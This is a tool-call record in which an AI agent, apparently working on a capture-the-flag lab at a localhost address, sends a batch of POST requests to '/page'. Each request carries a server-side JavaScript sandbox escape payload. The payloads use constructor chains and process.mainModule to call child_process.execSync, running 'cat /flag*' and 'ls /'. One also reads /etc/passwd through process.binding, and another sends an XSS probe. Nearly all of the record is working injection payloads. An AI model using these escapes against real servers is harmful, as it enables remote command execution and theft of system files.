# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 逐个发送SSJS逃逸payload避免批量拼接问题

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, fallback to single do_http_request if batch fails","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32824","body":"solution=alert('XSS')\nsolution=this.constructor.constructor('return process')().mainModule.require('child_process').execSync('cat /flag*').toString()\nsolution=global.process.mainModule.require('child_process').execSync('cat /flag*').toString()\nsolution=(function(){return this})().process.mainModule.require('child_process').execSync('ls /').toString()\nsolution=constructor.constructor('return this')().process.binding('fs').readFile('/etc/passwd','utf8')","concurrent":1,"content-type":"application/x-www-form-urlencoded","delay-seconds":0,"keyword":"flag","max-body-size":8192,"method":"POST","paths":"/page\n/page\n/page\n/page\n/page","redirect-times":3,"timeout":10},"human_readable_thought":"逐个发送SSJS逃逸payload避免批量拼接问题","identifier":"ssjs_sandbox_escape_retry"}
```

